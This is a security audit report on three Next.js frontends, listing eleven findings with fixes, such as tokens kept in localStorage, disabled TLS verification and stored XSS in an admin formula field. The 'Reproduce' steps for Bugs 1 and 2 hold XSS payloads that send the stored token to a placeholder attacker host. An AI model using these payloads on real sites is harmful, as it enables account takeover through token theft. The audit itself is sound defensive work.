# Module Audit Report: Frontends (Client, Trader, Admin)

## Executive Summary

All three Next.js frontends store JWT access tokens in `localStorage`, making any XSS vulnerability an immediate account takeover. Server-side API clients disable TLS certificate validation. The admin portal's basic-auth protection is optional and unconfigured by default. The payment iframe loads arbitrary URLs without validation. The invoice viewer uses a same-origin iframe with an external CDN script and no Subresource Integrity. Several XSS vectors exist in admin formula highlighting. These issues undermine the security of the entire platform regardless of backend hardening.

## Architecture Review

- **Framework:** Next.js 16 App Router.
- **State:** Zustand stores with `localStorage` persistence for auth tokens.
- **API clients:** Axios with Bearer token from `localStorage`; server-side `https.Agent({ rejectUnauthorized: false })`.
- **Payment:** Paymob iframe loaded from API response URL.
- **Admin protection:** Optional basic auth middleware.

## Business Logic Review

- Client checkout flow creates orders and redirects to payment page.
- Trader dashboard manages listings, orders, returns.
- Admin dashboard manages categories, items, BOM patterns, users, commissions.

## Security Review

- **Critical:** Tokens in `localStorage`.
- **High:** TLS verification disabled server-side.
- **High:** Admin basic auth optional.
- **High:** Payment iframe origin not validated.
- **High:** Stored XSS in admin BOM formula input.
- **Medium:** Invoice iframe same-origin with external script.
- **Medium:** Auth cookie removal flags mismatch.
- **Low:** Platform-specific `@next/swc-darwin-arm64` dependency.

## Performance Review

- `frontend-client` bundles Node `https` module in browser bundle.
- Platform-specific SWC compiler may break CI/Docker builds.

## Code Quality Review

- Mixed patterns for cookie handling across frontends.
- `dangerouslySetInnerHTML` used on user input.
- No `.dockerignore` files.

## Production Risks

1. XSS → token theft → full platform takeover.
2. MITM on SSR API calls due to disabled TLS verification.
3. Admin dashboard publicly accessible by default.
4. Phishing via attacker-controlled payment iframe.
5. Stored XSS in admin BOM patterns.
6. CDN compromise → invoice viewer script theft.

## Discovered Bugs

### Bug 1: JWT Token Stored in localStorage
- **Severity:** Critical
- **Location:**
  - `frontend-client/lib/store/auth.store.ts:39,59,76,111`
  - `frontend-client/lib/api/client.ts:49`
  - `frontend-trader/lib/store/auth.store.ts:55,82,100,180`
  - `frontend-trader/lib/api/client.ts:72`
  - `frontend-admin/lib/store/auth.store.ts:47,64,124,133`
  - `frontend-admin/lib/api/client.ts:35`
- **Why:** `localStorage` accessible to any script on origin.
- **Reproduce:** Inject `<script>fetch('https://attacker?c='+localStorage.getItem('token'))</script>`.
- **Best solution:** Move to httpOnly cookie issued by backend.

### Bug 2: Stored XSS in Admin BOM Formula Input
- **Severity:** High
- **Location:** `frontend-admin/app/dashboard/bom-patterns/new/page.tsx:44-54,68-70`; `frontend-admin/app/dashboard/bom-patterns/[id]/edit/page.tsx:45-55,69-71`
- **Why:** `highlightFormula()` injects raw formula into `dangerouslySetInnerHTML`.
- **Reproduce:** Enter formula `stops <img src=x onerror="fetch('https://attacker?c='+localStorage.getItem('token'))">`.
- **Best solution:** Escape formula before HTML wrapping.

### Bug 3: Payment Iframe Loads Arbitrary URLs
- **Severity:** High
- **Location:** `frontend-client/app/payment/page.tsx:166-171`
- **Why:** `iframe.src` set directly from API response without origin validation.
- **Best solution:** Validate origin and sandbox iframe.

### Bug 4: Nginx Missing Security Headers
- **Severity:** High
- **Location:** `nginx/conf.d/elevator.conf`
- **Why:** No `X-Frame-Options`, `Content-Security-Policy`, `X-Content-Type-Options`, `Referrer-Policy`.
- **Best solution:** Add headers; frame payment page only on own origin.

### Bug 5: SSR API Clients Disable TLS Verification
- **Severity:** High
- **Location:** `frontend-client/lib/api/client.ts:20,33-35,42-43`; `frontend-trader/lib/api/client.ts:51-54,61-67`; `frontend-admin/lib/api/client.ts:24-27,30`
- **Why:** `new https.Agent({ rejectUnauthorized: false })`.
- **Best solution:** Gate behind `NODE_ENV !== 'production'` or remove entirely.

### Bug 6: frontend-client Bundles Node https Module
- **Severity:** Medium
- **Location:** `frontend-client/lib/api/client.ts:20`
- **Why:** Import at top of file used in browser.
- **Best solution:** Move import inside `typeof window === 'undefined'` branch.

### Bug 7: Admin Basic Auth Optional and Unconfigured
- **Severity:** High
- **Location:** `frontend-admin/middleware.ts:13-16`; `.env.production.example`; `docker-compose.yml`
- **Why:** Middleware skips auth if env vars not set; production example lacks them.
- **Best solution:** Make mandatory in production; wire env vars.

### Bug 8: Admin Auth Store Never Sets Session Cookie
- **Severity:** Medium
- **Location:** `frontend-admin/lib/store/auth.store.ts`
- **Why:** No `auth-cookie.ts` helper; only `localStorage`.
- **Best solution:** Mirror client/trader cookie helpers.

### Bug 9: Invoice Viewer Same-Origin Iframe with External Script
- **Severity:** Medium
- **Location:** `frontend-client/app/invoice/[id]/page.tsx:228-233`; `backend/src/common/invoice-template.ts:125`
- **Why:** `srcDoc` executes in parent origin; loads `jsbarcode` from CDN without SRI.
- **Best solution:** Add `sandbox` and SRI or self-host script.

### Bug 10: Auth Cookie Removal Flags Mismatch
- **Severity:** Low/Medium
- **Location:** `frontend-client/lib/auth-cookie.ts:12-14`; `frontend-trader/lib/auth-cookie.ts:12-14`
- **Why:** `removeTokenCookie()` omits `secure` flag.
- **Best solution:** Use `__Host-token` prefix and identical flags.

### Bug 11: Platform-Specific SWC Dependency
- **Severity:** Medium
- **Location:** `frontend-client/package.json:19`; `frontend-trader/package.json:13`; `frontend-admin/package.json:13`
- **Why:** macOS-only `@next/swc-darwin-arm64` in dependencies.
- **Best solution:** Remove; let Next.js install correct optional package.

## Recommended Fixes

1. Move auth tokens to httpOnly cookies.
2. Escape admin formula input.
3. Validate payment iframe origin and sandbox it.
4. Add nginx security headers.
5. Remove/restrict TLS verification disabling.
6. Make admin basic auth mandatory.
7. Add cookie handling to admin store.
8. Sandbox invoice iframe and add SRI.

## Priority

- P0: localStorage tokens, admin XSS, payment iframe, nginx headers.
- P1: TLS verification, admin basic auth.
- P2: Cookie flags, SWC dependency, invoice sandbox.

## Estimated Fix Time

- Cookie-based auth refactor: 1–1.5 weeks across frontends.
- XSS + iframe + nginx fixes: 2–3 days.
- Admin auth wiring: 1–2 days.

## Confidence Level

High. Findings verified by direct code reads.
